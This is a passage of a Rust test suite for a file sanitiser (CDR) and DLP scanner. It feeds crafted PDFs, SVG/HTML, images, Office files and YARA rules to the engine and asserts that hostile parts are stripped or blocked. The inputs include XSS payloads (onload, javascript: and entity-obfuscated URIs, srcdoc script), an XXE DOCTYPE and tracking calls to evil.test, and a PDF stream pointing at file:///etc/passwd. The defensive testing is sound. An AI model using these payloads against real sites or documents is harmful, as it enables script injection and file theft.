    assert!(rep_cx
        .sanitisation_items
        .iter()
        .any(|i| i.code == "OOXML-CUSTOMXML"));
    let mut z_cx = ZipArchive::new(Cursor::new(out_cx.unwrap())).unwrap();
    assert!(z_cx.by_name("customXml/item1.xml").is_err());
}

// ============================================================================
// 5. PDF Deep Hardening
// ============================================================================

#[test]
fn pdf_comment_stream_confusion_depth_richmedia_extstream_and_trailing_eof() {
    let policy = CdrPolicy::preset_default();

    // 5a. Comment-stream confusion (`% stream\n ... endstream`) cannot hide /Encrypt or /JavaScript
    let confused_encrypt = b"%PDF-1.7\n% stream\n1 0 obj\n<< /Type /Catalog /Encrypt 2 0 R >>\nendobj\n% endstream\n%%EOF";
    let (rep_ce, out_ce) = protect_bytes(confused_encrypt, "document/pdf", "ce.pdf", &policy);
    assert_eq!(rep_ce.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_ce.result_code,
        ProcessingResultCode::PasswordProtectedDocument.code()
    );
    assert!(out_ce.is_none());

    let confused_js = b"%PDF-1.7\n% stream\n1 0 obj\n<< /Type /Catalog /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>\nendobj\n% endstream\n%%EOF";
    let (rep_cjs, out_cjs) = protect_bytes(confused_js, "document/pdf", "cjs.pdf", &policy);
    // F-03122b8c66: Malformed PDFs without a valid xref/trailer structure fail closed
    // (`Disallowed`) rather than falling back to regex/lexical stripping.
    assert_eq!(rep_cjs.outcome, CdrOutcome::Disallowed);
    assert!(out_cjs.is_none());

    // 5b. lopdf path: RichMedia, Screen, Movie, Sound, 3D, Collection, AF, Hide, external stream /F, trailing polyglot
    let mut doc = Document::with_version("1.7");
    let pages_id = doc.new_object_id();
    let rich_annot_id = doc.add_object(dictionary! {
        "Type" => "Annot",
        "Subtype" => "RichMedia",
        "RichMediaContent" => dictionary! { "Assets" => vec![] },
        "RichMediaSettings" => dictionary! {},
        "OnInstantiate" => Object::string_literal("exploit()"),
    });
    let screen_annot_id = doc.add_object(dictionary! {
        "Type" => "Annot",
        "Subtype" => "3D",
        "3DD" => dictionary! {},
        "3DA" => dictionary! {},
    });
    let hide_action_id = doc.add_object(dictionary! {
        "S" => "Hide",
        "T" => Object::string_literal("field1"),
    });
    let ext_stream_id = doc.add_object(Stream::new(
        dictionary! {
            "F" => Object::string_literal("file:///etc/passwd"),
            "FFilter" => "FlateDecode",
            "FDecodeParms" => dictionary! {},
        },
        b"BT ET".to_vec(),
    ));
    let page_id = doc.add_object(dictionary! {
        "Type" => "Page",
        "Parent" => pages_id,
        "MediaBox" => vec![0.into(), 0.into(), 612.into(), 792.into()],
        "Contents" => ext_stream_id,
        "Annots" => vec![rich_annot_id.into(), screen_annot_id.into()],
        "A" => hide_action_id,
    });
    doc.objects.insert(
        pages_id,
        Object::Dictionary(dictionary! {
            "Type" => "Pages",
            "Kids" => vec![page_id.into()],
            "Count" => 1,
        }),
    );
    let catalog_id = doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id,
        "Collection" => dictionary! { "View" => "D" },
        "AF" => vec![],
    });
    // Add an ObjStm to ensure prune_unreachable_objects strips it
    let _objstm_id = doc.add_object(Stream::new(
        dictionary! { "Type" => "ObjStm", "N" => 0, "First" => 0 },
        b"stale compressed object bytes".to_vec(),
    ));
    doc.trailer.set("Root", catalog_id);
    let mut pdf_bytes = Vec::new();
    doc.save_to(&mut pdf_bytes).unwrap();
    // Append trailing polyglot bytes after %%EOF
    pdf_bytes.extend_from_slice(b"TRAILING_PDF_POLYGLOT_PAYLOAD");

    let (rep_pdf, out_pdf) = protect_bytes(&pdf_bytes, "document/pdf", "media.pdf", &policy);
    assert_eq!(rep_pdf.outcome, CdrOutcome::Sanitised);
    let clean_pdf = out_pdf.unwrap();
    let clean_s = String::from_utf8_lossy(&clean_pdf);
    assert!(!clean_s.contains("TRAILING_PDF_POLYGLOT_PAYLOAD"));
    assert!(!clean_s.contains("/RichMedia"));
    assert!(!clean_s.contains("/OnInstantiate"));
    assert!(!clean_s.contains("/3DD"));
    assert!(!clean_s.contains("/3DA"));
    assert!(!clean_s.contains("/Collection"));
    assert!(!clean_s.contains("/AF"));
    assert!(!clean_s.contains("/Hide"));
    assert!(!clean_s.contains("/FFilter"));
    assert!(!clean_s.contains("/FDecodeParms"));
    assert!(!clean_s.contains("file:///etc/passwd"));
    assert!(!clean_s.contains("/ObjStm"));
    assert!(!clean_s.contains("stale compressed object bytes"));

    // Pass 2 idempotent
    let (rep_pdf2, _) = protect_bytes(&clean_pdf, "document/pdf", "media.pdf", &policy);
    assert_eq!(rep_pdf2.outcome, CdrOutcome::Clean);

    // 5c. Deep nesting (> 64 levels) fails closed with PDF-DEPTH
    let mut deep_doc = Document::with_version("1.7");
    let mut nested = Object::Integer(1);
    for _ in 0..80 {
        nested = Object::Array(vec![nested]);
    }
    let pages_id2 = deep_doc.new_object_id();
    deep_doc.objects.insert(
        pages_id2,
        Object::Dictionary(dictionary! { "Type" => "Pages", "Kids" => vec![], "Count" => 0 }),
    );
    let cat_id2 = deep_doc.add_object(dictionary! {
        "Type" => "Catalog",
        "Pages" => pages_id2,
        "Deep" => nested,
    });
    deep_doc.trailer.set("Root", cat_id2);
    let mut deep_bytes = Vec::new();
    deep_doc.save_to(&mut deep_bytes).unwrap();
    let (rep_deep, out_deep) = protect_bytes(&deep_bytes, "document/pdf", "deep.pdf", &policy);
    assert_eq!(rep_deep.outcome, CdrOutcome::Disallowed);
    assert_eq!(
        rep_deep.result_code,
        ProcessingResultCode::StructuralLimitExceeded.code()
    );
    assert!(out_deep.is_none());
}

// ============================================================================
// 6. HTML/SVG Deep Hardening
// ============================================================================

#[test]
fn html_svg_utf16_nesting_event_entity_uri_namespaces_smil_and_style() {
    let policy = CdrPolicy::preset_default();

    // 6a. UTF-16LE BOM HTML with <script> placed past 4 KiB offset
    let padding = " ".repeat(5000);
    let u16_html =
        format!("{padding}<html><body><h1>Title</h1><script>alert(1)</script></body></html>");
    let mut u16_bytes = vec![0xFFu8, 0xFEu8];
    for u in u16_html.encode_utf16() {
        u16_bytes.extend_from_slice(&u.to_le_bytes());
    }
    let (rep_u16, out_u16) = protect_bytes(&u16_bytes, "unknown", "page.bin", &policy);
    assert_eq!(rep_u16.engine, "html-svg-cdr");
    assert_eq!(rep_u16.outcome, CdrOutcome::Sanitised);
    let s_u16 = String::from_utf8_lossy(&out_u16.unwrap()).into_owned();
    assert!(s_u16.contains("Title"));
    assert!(!s_u16.to_ascii_lowercase().contains("<script"));

    // 6b. 5-level nested reconstruction converges cleanly
    let mut nested5 = r#"onload="1""#.to_string();
    for _ in 0..5 {
        nested5 = format!(r#"on {nested5}load="1""#);
    }
    let html5 = format!("<html><body {nested5}><p>Safe</p></body></html>");
    let (rep5, out5) = protect_bytes(html5.as_bytes(), "code/html", "nest5.html", &policy);
    assert_eq!(rep5.outcome, CdrOutcome::Sanitised);
    let clean5 = String::from_utf8_lossy(&out5.unwrap()).into_owned();
    assert!(!clean5.to_ascii_lowercase().contains("onload="));

    // 6c. 20-level adversarial nesting fails closed (Disallowed, HTML-NESTING)
    let mut nested20 = r#"onload="1""#.to_string();
    for _ in 0..20 {
        nested20 = format!(r#"on {nested20}load="1""#);
    }
    let html20 = format!("<html><body {nested20}></body></html>");
    let (rep20, out20) = protect_bytes(html20.as_bytes(), "code/html", "nest20.html", &policy);
    assert_eq!(rep20.outcome, CdrOutcome::Disallowed);
    assert!(rep20.issue_items.iter().any(|i| i.code == "HTML-NESTING"));
    assert!(out20.is_none());

    // 6d. Slash/quote-adjacent event handlers, entity/control URIs, namespaced tags, SMIL, external DOCTYPE, style, base, meta refresh, srcdoc
    let evil_svg = br#"<!DOCTYPE svg SYSTEM "http://evil.test/xxe.dtd">
<?xml-stylesheet type="text/xsl" href="http://evil.test/s.xsl"?>
<svg xmlns="http://www.w3.org/2000/svg" xmlns:svg="http://www.w3.org/2000/svg" xmlns:xhtml="http://www.w3.org/1999/xhtml">
  <svg/onload=alert(1)>
  <img src="ok.png"onerror=alert(2)>
  <svg:script>evil()</svg:script>
  <xhtml:iframe srcdoc="<script>x</script>"></xhtml:iframe>
  <a href="&#106;avascript:alert(3)">e1</a>
  <a href="&#x6a;ava&#x09;script&colon;alert(4)">e2</a>
  <a href=javascript:alert(5)>e3</a>
  <a href="data:image/svg+xml;base64,PHN2Zz4=">e4</a>
  <a href="data:text/html,<script>1</script>">e5</a>
  <animate attributeName="href" to="javascript:alert(6)"/>
  <set attributeName="onmouseover" to="alert(7)"/>
  <animateTransform attributeName="transform" type="rotate"/>
  <handler type="text/ecmascript">alert(8)</handler>
  <use href="https://evil.test/a.svg#x"/>
  <feImage href="https://evil.test/track.png"/>
  <base href="https://evil.test/"/>
  <meta http-equiv="refresh" content="0;url=https://evil.test"/>
  <style>body{background:url(https://evil.test)}</style>
  <div style="width:expression(alert(9));color:red">KeepText</div>
  <div style="background:url(https://evil.test/px)">KeepText2</div>
  <div style="color: blue">BenignStyle</div>
  <circle cx="5" cy="5" r="3"/>
</svg>"#;

    let (rep_svg, out_svg) = protect_bytes(evil_svg, "image/svg+xml", "evil.svg", &policy);
    assert_eq!(rep_svg.outcome, CdrOutcome::Sanitised);
    let clean_svg = String::from_utf8_lossy(&out_svg.unwrap()).into_owned();
    let lower = clean_svg.to_ascii_lowercase();
    assert!(!lower.contains("<!doctype"));
    assert!(!lower.contains("xml-stylesheet"));
    assert!(!lower.contains("onload="));
    assert!(!lower.contains("onerror="));
    assert!(!lower.contains("svg:script"));
    assert!(!lower.contains("xhtml:iframe"));
    assert!(!lower.contains("srcdoc="));
    assert!(!lower.contains("javascript:"));
    assert!(!lower.contains("&#106;"));
    assert!(!lower.contains("data:image/svg+xml"));
    assert!(!lower.contains("data:text/html"));
    assert!(!lower.contains("<animate"));
    assert!(!lower.contains("<set"));
    assert!(!lower.contains("<handler"));
    assert!(!lower.contains("<use"));
    assert!(!lower.contains("<feimage"));
    assert!(!lower.contains("<base"));
    assert!(!lower.contains("refresh"));
    assert!(!lower.contains("<style"));
    assert!(!lower.contains("expression("));
    assert!(!lower.contains("url(https://evil.test"));
    assert!(clean_svg.contains("KeepText"));
    assert!(clean_svg.contains("BenignStyle"));
    assert!(clean_svg.contains("color: blue"));
    assert!(clean_svg.contains("<circle"));

    // Pass 2 idempotent!
    let (rep_svg2, _) = protect_bytes(clean_svg.as_bytes(), "image/svg+xml", "evil.svg", &policy);
    assert_eq!(rep_svg2.outcome, CdrOutcome::Clean);
}

// ============================================================================
// 7. Image CDR Hardening
// ============================================================================

#[test]
fn image_corrupt_fail_closed_jpeg_app0_webp_fourcc_bmp_gap_and_gif_trailer_ext() {
    let policy = CdrPolicy::preset_default();

    // 7a. Corrupt JPEG and PNG fail closed with IMG-CORRUPT (never returned as Clean)
    let corrupt_jpg = [0xFFu8, 0xD8, 0xFF, 0xDA, 0x00, 0x02, 0xFF, 0xD9];
    let (rep_cj, out_cj) = protect_bytes(&corrupt_jpg, "image/jpeg", "bad.jpg", &policy);
    assert_eq!(rep_cj.outcome, CdrOutcome::Disallowed);
    assert!(rep_cj.issue_items.iter().any(|i| i.code == "IMG-CORRUPT"));
    assert!(out_cj.is_none());

    let mut corrupt_png = b"\x89PNG\r\n\x1a\n".to_vec();
    // Valid-length IHDR + bad IDAT + IEND with bogus CRCs
    corrupt_png.extend_from_slice(&13u32.to_be_bytes());
    corrupt_png.extend_from_slice(b"IHDR");
    corrupt_png.extend_from_slice(&[0, 0, 0, 2, 0, 0, 0, 2, 8, 2, 0, 0, 0]);
    corrupt_png.extend_from_slice(&[0xDE, 0xAD, 0xBE, 0xEF]);
    corrupt_png.extend_from_slice(&0u32.to_be_bytes());
    corrupt_png.extend_from_slice(b"IEND");
    corrupt_png.extend_from_slice(&[0xDE, 0xAD, 0xBE, 0xEF]);
    let (rep_cp, out_cp) = protect_bytes(&corrupt_png, "image/png", "bad.png", &policy);
    assert_eq!(rep_cp.outcome, CdrOutcome::Disallowed);
    assert!(rep_cp.issue_items.iter().any(|i| i.code == "IMG-CORRUPT"));
    assert!(out_cp.is_none());

    // 7b. Extra / non-standard JPEG APP0 flagged and stripped
    let base_jpg = encode_img(&make_real_rgb_img(8, 8), ImageFormat::Jpeg);
    let mut extra_app0 = Vec::new();
    extra_app0.extend_from_slice(&[0xFF, 0xD8]);
    let rogue_app0 = b"ROGUE_APP0_HIDDEN_PAYLOAD";
    extra_app0.extend_from_slice(&[0xFF, 0xE0]);
    extra_app0.extend_from_slice(&((rogue_app0.len() + 2) as u16).to_be_bytes());
    extra_app0.extend_from_slice(rogue_app0);
    extra_app0.extend_from_slice(&base_jpg[2..]);
    let (rep_a0, out_a0) = protect_bytes(&extra_app0, "image/jpeg", "app0.jpg", &policy);
    assert_eq!(rep_a0.outcome, CdrOutcome::Sanitised);
    assert!(rep_a0
        .sanitisation_items
        .iter()
        .any(|i| i.location == "jpeg/APP0"));
    let clean_a0 = out_a0.unwrap();
    assert!(!clean_a0.windows(10).any(|w| w == b"ROGUE_APP0"));
    assert_eq!(
        protect_bytes(&clean_a0, "image/jpeg", "app0.jpg", &policy)
            .0
            .outcome,
        CdrOutcome::Clean
    );

    // 7c. WebP unknown FourCC chunk (`JUNK`) flagged and stripped
    let base_webp = encode_img(&make_real_rgb_img(8, 8), ImageFormat::WebP);
    let junk_payload = b"SECRET_JUNK_CHUNK_DATA";
    let mut chunks = base_webp[12..].to_vec();
    chunks.extend_from_slice(b"JUNK");
    chunks.extend_from_slice(&(junk_payload.len() as u32).to_le_bytes());
    chunks.extend_from_slice(junk_payload);
    if junk_payload.len() % 2 == 1 {
        chunks.push(0);
    }
    let mut dirty_webp = Vec::new();
    dirty_webp.extend_from_slice(b"RIFF");
    dirty_webp.extend_from_slice(&((4 + chunks.len()) as u32).to_le_bytes());
    dirty_webp.extend_from_slice(b"WEBP");
    dirty_webp.extend_from_slice(&chunks);
    let (rep_wp, out_wp) = protect_bytes(&dirty_webp, "image/webp", "junk.webp", &policy);
    assert_eq!(rep_wp.outcome, CdrOutcome::Sanitised);
    assert!(rep_wp
        .sanitisation_items
        .iter()
        .any(|i| i.location == "webp/JUNK"));
    let clean_wp = out_wp.unwrap();
    assert!(!clean_wp.windows(11).any(|w| w == b"SECRET_JUNK"));

    // 7d. BMP header-to-pixel gap and inflated bfSize flagged and cleanly re-encoded
    let base_bmp = encode_img(&make_real_rgb_img(8, 8), ImageFormat::Bmp);
    let mut gap_bmp = Vec::new();
    let hidden_gap = b"HIDDEN_BMP_HEADER_GAP_PAYLOAD_32";
    let old_off = u32::from_le_bytes([base_bmp[10], base_bmp[11], base_bmp[12], base_bmp[13]]);
    let new_off = old_off + hidden_gap.len() as u32;
    let new_size = (base_bmp.len() + hidden_gap.len()) as u32;
    gap_bmp.extend_from_slice(&base_bmp[..old_off as usize]);
    gap_bmp[2..6].copy_from_slice(&new_size.to_le_bytes());
    gap_bmp[10..14].copy_from_slice(&new_off.to_le_bytes());
    gap_bmp.extend_from_slice(hidden_gap);
    gap_bmp.extend_from_slice(&base_bmp[old_off as usize..]);
    let (rep_gap, out_gap) = protect_bytes(&gap_bmp, "image/bmp", "gap.bmp", &policy);
    assert_eq!(rep_gap.outcome, CdrOutcome::Sanitised);
    let clean_gap = out_gap.unwrap();
    assert!(!clean_gap.windows(10).any(|w| w == b"HIDDEN_BMP"));

    // Inflated bfSize hiding trailing payload
    let mut inflated_bmp = base_bmp.clone();
    inflated_bmp.extend_from_slice(b"INFLATED_BFSIZE_PAYLOAD");
    let inflated_len = inflated_bmp.len() as u32;
    inflated_bmp[2..6].copy_from_slice(&inflated_len.to_le_bytes());
    let (rep_inf, out_inf) = protect_bytes(&inflated_bmp, "image/bmp", "inf.bmp", &policy);
    assert_eq!(rep_inf.outcome, CdrOutcome::Sanitised);
    let clean_inf = out_inf.unwrap();
    assert!(!clean_inf.windows(15).any(|w| w == b"INFLATED_BFSIZE"));

    // 7e. GIF missing 0x3B trailer fails closed; PlainText (0x01) and Application (0xFF) extensions stripped
    let base_gif = encode_img(
        &DynamicImage::ImageRgba8(RgbaImage::from_pixel(4, 4, Rgba([10, 20, 30, 255]))),
        ImageFormat::Gif,
    );
    assert_eq!(*base_gif.last().unwrap(), 0x3B);
    let truncated_gif = &base_gif[..base_gif.len() - 1];
    let (rep_tgif, out_tgif) = protect_bytes(truncated_gif, "image/gif", "trunc.gif", &policy);
    assert_eq!(rep_tgif.outcome, CdrOutcome::Disallowed);
    assert!(rep_tgif.issue_items.iter().any(|i| i.code == "IMG-CORRUPT"));
    assert!(out_tgif.is_none());

    let mut ext_gif = base_gif[..base_gif.len() - 1].to_vec();
    // PlainText extension (0x21 0x01)
    ext_gif.extend_from_slice(&[0x21, 0x01, 0x0C, 0, 0, 0, 0, 4, 0, 4, 0, 4, 4, 0, 0]);
    ext_gif.push(5);
    ext_gif.extend_from_slice(b"HELLO");
    ext_gif.push(0x00);
    // Application extension (0x21 0xFF) spoofing NETSCAPE2.0 with extra payload
    ext_gif.extend_from_slice(&[0x21, 0xFF, 0x0B]);
    ext_gif.extend_from_slice(b"NETSCAPE2.0");
    ext_gif.push(10);
    ext_gif.extend_from_slice(b"SMUGGLED!!");
    ext_gif.push(0x00);
    ext_gif.push(0x3B);
    let (rep_egif, out_egif) = protect_bytes(&ext_gif, "image/gif", "ext.gif", &policy);
    assert_eq!(rep_egif.outcome, CdrOutcome::Sanitised);
    let clean_egif = out_egif.unwrap();
    assert!(!clean_egif.windows(8).any(|w| w == b"SMUGGLED"));
}

// ============================================================================
// 8. YARA Engine Hardening
// ============================================================================

#[test]
fn yara_utf8_safety_hex_jump_and_step_budget_and_condition_depth_cap() {
    // 8a. Non-ASCII UTF-8 bytes in comments, strings, body, and conditions NEVER panic
    let utf8_rule = r#"
rule Utf8_Safe_Rule {
    meta:
        description = "Café naïve résumé 🚀"
    // comment with émoji 🔥 and €uro
    /* multi-line comment with 日本語 */
    strings:
        $a = "héllo"
    condition:
        $a and filesize < 10KB
}
"#;
    let parsed = parse_yara_rules(utf8_rule).expect("valid UTF-8 YARA rule must parse");
    assert_eq!(parsed.len(), 1);
    let hit = evaluate_rule(&parsed[0], "prefix héllo suffix".as_bytes()).unwrap();
    assert!(hit.is_some());

    // Malformed non-ASCII right after integer (`10€`) or in rule body must return Err, NEVER panic
    let bad_utf8_cond = r#"
rule Bad_Utf8_Cond {
    strings:
        $a = "test"
    condition:
        filesize < 10€
}
"#;
    let parsed_bad = parse_yara_rules(bad_utf8_cond).unwrap();
    assert!(evaluate_rule(&parsed_bad[0], b"test").is_err());

    let bad_utf8_body = "rule Bad_Body { €é日本語 condition: true }";
    let parsed_body = parse_yara_rules(bad_utf8_body).unwrap();
    assert!(evaluate_rule(&parsed_body[0], b"x").unwrap().is_some());

    let bad_utf8_hex_escape = r#"rule Bad_Esc { strings: $a = "\x€" condition: $a }"#;
    let _ = parse_yara_rules(bad_utf8_hex_escape);

    // 8b. Pathological hex jump rule finishes fast under MAX_HEX_JUMP + MAX_HEX_STEPS budget
    let bomb_rule = r#"
rule Hex_Jump_Bomb {
    strings:
        $h = { 41 [0-999999] 41 [0-999999] 41 [0-999999] 41 [0-999999] 42 }
    condition:
        $h
}
"#;
    let parsed_bomb = parse_yara_rules(bomb_rule).unwrap();
    let payload = vec![0x41u8; 256]; // All 'A', no 'B' -> worst-case exponential backtracking without budget
    let start = std::time::Instant::now();
    let res = evaluate_rule(&parsed_bomb[0], &payload).unwrap();
    assert!(res.is_none());
    assert!(
        start.elapsed().as_secs() < 2,
        "pathological hex jump rule must terminate quickly under step budget"
    );

    // 8c. Condition recursion depth cap (> 64 nested parens or `not` chains) fails cleanly
    let deep_parens = format!("{}true{}", "(".repeat(120), ")".repeat(120));
    let deep_rule_src = format!("rule Deep_Cond {{ condition: {deep_parens} }}");
    let deep_rules = parse_yara_rules(&deep_rule_src).unwrap();
    let err = evaluate_rule(&deep_rules[0], b"x").unwrap_err();
    assert!(
        err.contains("recursion depth"),
        "expected recursion depth error, got: {err}"
    );

    let deep_not = format!("{}true", "not ".repeat(120));
    let deep_not_src = format!("rule Deep_Not {{ condition: {deep_not} }}");
    let deep_not_rules = parse_yara_rules(&deep_not_src).unwrap();
    let err_not = evaluate_rule(&deep_not_rules[0], b"x").unwrap_err();
    assert!(err_not.contains("recursion depth"));
}

#[test]
fn dlp_reads_web_pages_as_displayed_and_blocks_what_it_cannot_redact() {
    let policy = DlpPolicy::preset_redact();
    let page = |card: &str| format!("<html><body><p>Card {card}</p></body></html>");
    let redact = |card: &str| redact_bytes_dlp(page(card).as_bytes(), "", "a.html", &policy);

    let (report, output) = redact("4111 1111 1111 1111");
    assert!(report.redacted && !report.blocked, "{report:?}");
    assert!(!String::from_utf8(output.unwrap()).unwrap().contains("4111"));

    for card in [
        "4111 <b>1111</b> 1111 1111",
        "4111 11&#49;1 1111 1111",
        "4111 1111\u{200B} 1111 1111",
        // Once in full, which can be redacted, and once broken up, which cannot.
        "4111 1111 1111 1111 or 4111 <b>1111</b> 1111 1111",
        "4111 1111 1111 1111 or 4111 1111\u{200B} 1111 1111",
    ] {
        let (report, output) = redact(card);
        assert!(report.blocked && output.is_none(), "{card}: {report:?}");
        let zip = make_zip(&[("a.html", page(card).as_bytes())]);
        let report = scan_bytes_dlp(&zip, "", "a.zip", &policy);
        assert!(!report.findings.is_empty(), "{card} in a zip");
    }

    let rtf = r"{\rtf1\ansi Card 4111 \b 1111\b0  1111 1111\par}";
    let (report, output) = redact_bytes_dlp(rtf.as_bytes(), "", "a.rtf", &policy);
    assert!(report.blocked && output.is_none(), "{report:?}");

    // How macOS saves a run that starts with a space.
    let content = "<office:document-content><text:p><text:span>Card 4111 1111</text:span>\
        <text:span><text:s/>1111 1111</text:span></text:p></office:document-content>";
    let odt = make_zip(&[
        ("mimetype", b"application/vnd.oasis.opendocument.text"),
        ("content.xml", content.as_bytes()),
    ]);
    let (report, output) = redact_bytes_dlp(&odt, "", "a.odt", &policy);
    assert!(report.blocked && output.is_none(), "{report:?}");
}

#[test]
fn a_plain_picture_is_not_a_bomb_but_many_are() {
    use lopdf::{dictionary, Object, Stream};
    let policy = CdrPolicy::preset_default();

    // A screenshot that is mostly white, as older programs paste one.
    let mut screenshot = b"BM".to_vec();
    let size = 1200 * 900 * 3u32;
    for number in [
        size + 54,
        0,
        54,
        40,
        1200,
        900,
        24 << 16 | 1,
        0,
        size,
        0,
        0,
        0,
        0,
    ] {
        screenshot.extend(number.to_le_bytes());
    }
    screenshot.resize(54 + size as usize, 0xFF);
    let docx = make_zip(&[
        (
            "[Content_Types].xml",
            br#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="rels" ContentType="application/vnd.openxmlformats-package.relationships+xml"/><Default Extension="bmp" ContentType="image/bmp"/><Override PartName="/word/document.xml" ContentType="application/vnd.openxmlformats-officedocument.wordprocessingml.document.main+xml"/></Types>"#,
        ),
        (
            "_rels/.rels",
            br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/officeDocument" Target="word/document.xml"/></Relationships>"#,
        ),
        (
            "word/document.xml",
            br#"<w:document xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main"><w:body/></w:document>"#,
        ),
        (
            "word/_rels/document.xml.rels",
            br#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.bmp"/></Relationships>"#,
        ),
        ("word/media/image1.bmp", &screenshot),
    ]);
    assert!(docx.len() * 100 < screenshot.len());
    let (report, out) = protect_bytes(&docx, "document/office/word", "a.docx", &policy);
    assert!(out.is_some(), "{:?}", report.issue_items);

    // Each of these would be fine by itself.
    let pdf = |masks: usize| {
        let mut doc = lopdf::Document::with_version("1.7");
        let mut mask = Stream::new(dictionary! {}, vec![0; 6 * 1024 * 1024]);
        mask.compress().unwrap();
        let pages = doc.new_object_id();
        let contents: Vec<Object> = (0..masks)
            .map(|_| doc.add_object(mask.clone()).into())
            .collect();
        let page = doc.add_object(dictionary! {
            "Type" => "Page", "Parent" => pages, "Contents" => contents,
        });
        doc.objects.insert(
            pages,
            dictionary! { "Type" => "Pages", "Kids" => vec![page.into()], "Count" => 1 }.into(),
        );
        let root = doc.add_object(dictionary! { "Type" => "Catalog", "Pages" => pages });
        doc.trailer.set("Root", root);
        let mut out = Vec::new();
        doc.save_to(&mut out).unwrap();
        protect_bytes(&out, "document/pdf", "a.pdf", &policy).0
    };
    let two = pdf(2);
    assert_ne!(two.outcome, CdrOutcome::Disallowed, "{:?}", two.issue_items);
    let ten = pdf(10);
    assert_eq!(ten.outcome, CdrOutcome::Disallowed);
    assert_eq!(ten.issue_items[0].code, "SYS-STREAMBOMB");
}

/// Rebuild a file made of these parts, and return one of them as it is afterwards.
fn rebuilt_part(parts: &[(&str, &str)], kind: &str, name: &str, wanted: &str) -> String {
    use std::io::Read as _;
    let mut files = vec![(
        "[Content_Types].xml",
        r#"<Types xmlns="http://schemas.openxmlformats.org/package/2006/content-types"><Default Extension="xml" ContentType="application/xml"/></Types>"#,
    )];
    files.extend(parts);
    let files: Vec<_> = files.iter().map(|(n, d)| (*n, d.as_bytes())).collect();
    let policy = CdrPolicy::preset_default();
    let (report, out) = protect_bytes(&make_zip(&files), kind, name, &policy);
    let out = out.unwrap_or_else(|| panic!("{:?}", report.issue_items));
    let mut zip = zip::ZipArchive::new(Cursor::new(out)).unwrap();
    let mut text = String::new();
    zip.by_name(wanted)
        .unwrap()
        .read_to_string(&mut text)
        .unwrap();
    text
}

#[test]
fn the_outline_of_a_shape_is_not_a_tracked_change() {
    let outline = "<a:path w=\"9\" h=\"9\"><a:moveTo><a:pt x=\"0\" y=\"0\"/></a:moveTo>\
                   <a:lnTo><a:pt x=\"9\" y=\"9\"/></a:lnTo><a:close/>\
                   <a:moveTo><a:pt x=\"1\" y=\"1\"/></a:moveTo></a:path>";
    let slide = format!(
        "<p:sld xmlns:p=\"http://schemas.openxmlformats.org/presentationml/2006/main\" \
         xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\">{outline}</p:sld>"
    );
    let parts = [
        ("ppt/presentation.xml", "<p:presentation xmlns:p=\"p\"/>"),
        ("ppt/slides/slide1.xml", &slide),
        // Has to be removed, so that the file is rebuilt.
        ("docProps/custom.xml", "<Properties/>"),
    ];
    let kind = "document/office/powerpoint";
    let after = rebuilt_part(&parts, kind, "a.pptx", "ppt/slides/slide1.xml");
    assert!(after.contains(outline), "{after}");

    let document = format!(
        "<w:document xmlns:w=\"http://schemas.openxmlformats.org/wordprocessingml/2006/main\" \
         xmlns:a=\"http://schemas.openxmlformats.org/drawingml/2006/main\"><w:body>{outline}<w:p>\
         <w:moveTo w:author=\"Alice\"><w:r><w:t>moved here</w:t></w:r></w:moveTo>\
         <w:moveFrom w:author=\"Alice\"><w:r><w:t>moved away</w:t></w:r></w:moveFrom></w:p>\
         <w:p><w:moveToRangeStart w:author=\"Alice\"/><w:pPr><w:rPr><w:ins w:author=\"Alice\"/>\
         <w:del w:author=\"Alice\"/></w:rPr></w:pPr></w:p><w:tbl><w:tblPr><w:tblPrChange w:author=\"Alice\"><w:tblPr/></w:tblPrChange></w:tblPr>\
         </w:tbl><w:sectPr><w:sectPrChange w:author=\"Alice\"/></w:sectPr></w:body></w:document>"
    );
    let parts = [("word/document.xml", document.as_str())];
    let kind = "document/office/word";
    let after = rebuilt_part(&parts, kind, "a.docx", "word/document.xml");
    assert!(
        after.contains(outline) && after.contains("moved here"),
        "{after}"
    );
    for gone in ["moved away", "Alice", "w:moveTo", "Change"] {
        assert!(!after.contains(gone), "{gone}: {after}");
    }
}

#[test]
fn a_note_stands_in_for_a_drawing_that_cannot_be_rebuilt() {
    let policy = CdrPolicy::preset_default();
    let types = r#"<c:Types xmlns:c="http://schemas.openxmlformats.org/package/2006/content-types"><c:Default Extension="emf" ContentType="image/x-emf"/><c:Default Extension="xml" ContentType="application/xml"/></c:Types>"#;
    let rels = r#"<Relationships xmlns="http://schemas.openxmlformats.org/package/2006/relationships"><Relationship Id="rId1" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/image" Target="media/image1.emf"/></Relationships>"#;
    let docx = make_zip(&[
        ("[Content_Types].xml", types.as_bytes()),
        ("word/document.xml", b"<w:document xmlns:w=\"w\"/>"),
        ("word/_rels/document.xml.rels", rels.as_bytes()),
        ("word/media/image1.emf", b"\x01\0\0\0\x02"),
        ("word/media/image2.bin", b"MZ"),
    ]);
    let kind = "document/office/word";
    let (report, out) = protect_bytes(&docx, kind, "a.docx", &policy);
    let out = out.unwrap_or_else(|| panic!("{:?}", report.issue_items));
    let again = protect_bytes(&out, kind, "a.docx", &policy).0;
    assert_eq!(
        again.outcome,
        CdrOutcome::Clean,
        "{:?}",
        again.sanitisation_items
    );

    let mut zip = zip::ZipArchive::new(Cursor::new(out)).unwrap();
    let mut read = |name: &str| {
        let mut part = Vec::new();
        std::io::Read::read_to_end(&mut zip.by_name(name).unwrap(), &mut part).unwrap();
        part
    };
    assert!(read("word/media/image1.emf").starts_with(b"\x89PNG"));
    let types = String::from_utf8(read("[Content_Types].xml")).unwrap();
    let entry =
        r#"<c:Override PartName="/word/media/image1.emf" ContentType="image/png"/></c:Types>"#;
    assert!(types.ends_with(entry), "{types}");
    let rels = String::from_utf8(read("word/_rels/document.xml.rels")).unwrap();
    assert!(rels.contains("media/image1.emf"), "{rels}");
    assert!(zip.by_name("word/media/image2.bin").is_err());
}

#[test]
fn a_title_that_a_document_shows_stays_when_its_metadata_goes() {
